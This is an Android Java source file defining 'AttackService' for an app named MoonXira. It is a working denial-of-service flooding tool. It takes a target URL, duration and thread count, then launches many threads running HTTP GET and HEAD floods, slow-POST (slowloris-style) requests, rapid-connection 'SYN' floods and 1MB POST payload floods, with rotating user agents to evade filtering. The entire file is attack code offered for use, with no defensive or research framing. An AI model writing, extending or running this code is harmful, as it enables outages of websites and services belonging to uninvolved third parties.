package com.moonxira.app.services;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Intent;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import androidx.core.app.NotificationCompat;
import com.moonxira.app.R;
import java.io.IOException;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.concurrent.atomic.AtomicBoolean;

public class AttackService extends Service {
    
    private static final String CHANNEL_ID = "AttackServiceChannel";
    private static final int NOTIFICATION_ID = 1;
    
    private ExecutorService executorService;
    private AtomicBoolean isRunning = new AtomicBoolean(false);
    private Handler handler = new Handler(Looper.getMainLooper());
    
    private String method;
    private String target;
    private int duration;
    private int threads;
    
    @Override
    public void onCreate() {
        super.onCreate();
        createNotificationChannel();
    }
    
    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        if (intent != null) {
            method = intent.getStringExtra("method");
            target = intent.getStringExtra("target");
            duration = intent.getIntExtra("duration", 60);
            threads = intent.getIntExtra("threads", 100);
            
            startForeground(NOTIFICATION_ID, createNotification());
            startAttack();
        }
        
        return START_STICKY;
    }
    
    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }
    
    @Override
    public void onDestroy() {
        super.onDestroy();
        stopAttack();
    }
    
    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel serviceChannel = new NotificationChannel(
                CHANNEL_ID,
                "Attack Service Channel",
                NotificationManager.IMPORTANCE_LOW
            );
            
            NotificationManager manager = getSystemService(NotificationManager.class);
            if (manager != null) {
                manager.createNotificationChannel(serviceChannel);
            }
        }
    }
    
    private Notification createNotification() {
        return new NotificationCompat.Builder(this, CHANNEL_ID)
            .setContentTitle("MoonXira Attack Running")
            .setContentText("Method: " + method + " | Target: " + target)
            .setSmallIcon(R.drawable.ic_notification)
            .setPriority(NotificationCompat.PRIORITY_LOW)
            .setOngoing(true)
            .build();
    }
    
    private void startAttack() {
        if (isRunning.get()) {
            return;
        }
        
        isRunning.set(true);
        executorService = Executors.newFixedThreadPool(threads);
        
        // Schedule attack to stop after duration
        handler.postDelayed(() -> {
            stopAttack();
            stopSelf();
        }, duration * 1000);
        
        // Start attack threads based on method
        for (int i = 0; i < threads; i++) {
            executorService.submit(this::executeAttack);
        }
    }
    
    private void stopAttack() {
        isRunning.set(false);
        if (executorService != null && !executorService.isShutdown()) {
            executorService.shutdownNow();
        }
    }
    
    private void executeAttack() {
        while (isRunning.get()) {
            try {
                switch (method) {
                    case "MoonXHttp":
                        performHttpAttack();
                        break;
                    case "MoonXFast":
                        performFastAttack();
                        break;
                    case "MoonXSlow":
                        performSlowAttack();
                        break;
                    case "MoonXSyn":
                        performSynAttack();
                        break;
                    case "MoonXGbps":
                        performGbpsAttack();
                        break;
                    default:
                        performDefaultAttack();
                        break;
                }
                
                // Small delay to prevent overwhelming
                Thread.sleep(10);
                
            } catch (InterruptedException e) {
                Thread.currentThread().interrupt();
                break;
            } catch (Exception e) {
                // Log error but continue
                e.printStackTrace();
            }
        }
    }
    
    private void performHttpAttack() throws IOException {
        URL url = new URL(target);
        HttpURLConnection connection = (HttpURLConnection) url.openConnection();
        connection.setRequestMethod("GET");
        connection.setConnectTimeout(5000);
        connection.setReadTimeout(5000);
        connection.setRequestProperty("User-Agent", generateRandomUserAgent());
        connection.setRequestProperty("Accept", "*/*");
        connection.setRequestProperty("Connection", "keep-alive");
        
        try {
            connection.getResponseCode();
        } finally {
            connection.disconnect();
        }
    }
    
    private void performFastAttack() throws IOException {
        URL url = new URL(target);
        HttpURLConnection connection = (HttpURLConnection) url.openConnection();
        connection.setRequestMethod("HEAD");
        connection.setConnectTimeout(1000);
        connection.setReadTimeout(1000);
        
        try {
            connection.getResponseCode();
        } finally {
            connection.disconnect();
        }
    }
    
    private void performSlowAttack() throws IOException, InterruptedException {
        URL url = new URL(target);
        HttpURLConnection connection = (HttpURLConnection) url.openConnection();
        connection.setRequestMethod("POST");
        connection.setConnectTimeout(30000);
        connection.setReadTimeout(30000);
        connection.setDoOutput(true);
        
        // Send data slowly
        connection.getOutputStream().write("data=".getBytes());
        Thread.sleep(1000);
        connection.getOutputStream().write("slow".getBytes());
        Thread.sleep(1000);
        connection.getOutputStream().flush();
        
        try {
            connection.getResponseCode();
        } finally {
            connection.disconnect();
        }
    }
    
    private void performSynAttack() throws IOException {
        // Simulate SYN flood with rapid connections
        for (int i = 0; i < 10; i++) {
            URL url = new URL(target);
            HttpURLConnection connection = (HttpURLConnection) url.openConnection();
            connection.setConnectTimeout(100);
            connection.setReadTimeout(100);
            
            try {
                connection.connect();
            } catch (Exception ignored) {
                // Expected to fail/timeout
            } finally {
                connection.disconnect();
            }
        }
    }
    
    private void performGbpsAttack() throws IOException {
        URL url = new URL(target);
        HttpURLConnection connection = (HttpURLConnection) url.openConnection();
        connection.setRequestMethod("POST");
        connection.setDoOutput(true);
        
        // Send large payload
        byte[] payload = new byte[1024 * 1024]; // 1MB
        connection.getOutputStream().write(payload);
        connection.getOutputStream().flush();
        
        try {
            connection.getResponseCode();
        } finally {
            connection.disconnect();
        }
    }
    
    private void performDefaultAttack() throws IOException {
        performHttpAttack();
    }
    
    private String generateRandomUserAgent() {
        String[] userAgents = {
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36",
            "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36",
            "Mozilla/5.0 (iPhone; CPU iPhone OS 14_7_1 like Mac OS X) AppleWebKit/605.1.15",
            "Mozilla/5.0 (Android 11; Mobile; rv:68.0) Gecko/68.0 Firefox/88.0"
        };
        
        return userAgents[(int) (Math.random() * userAgents.length)];
    }
}
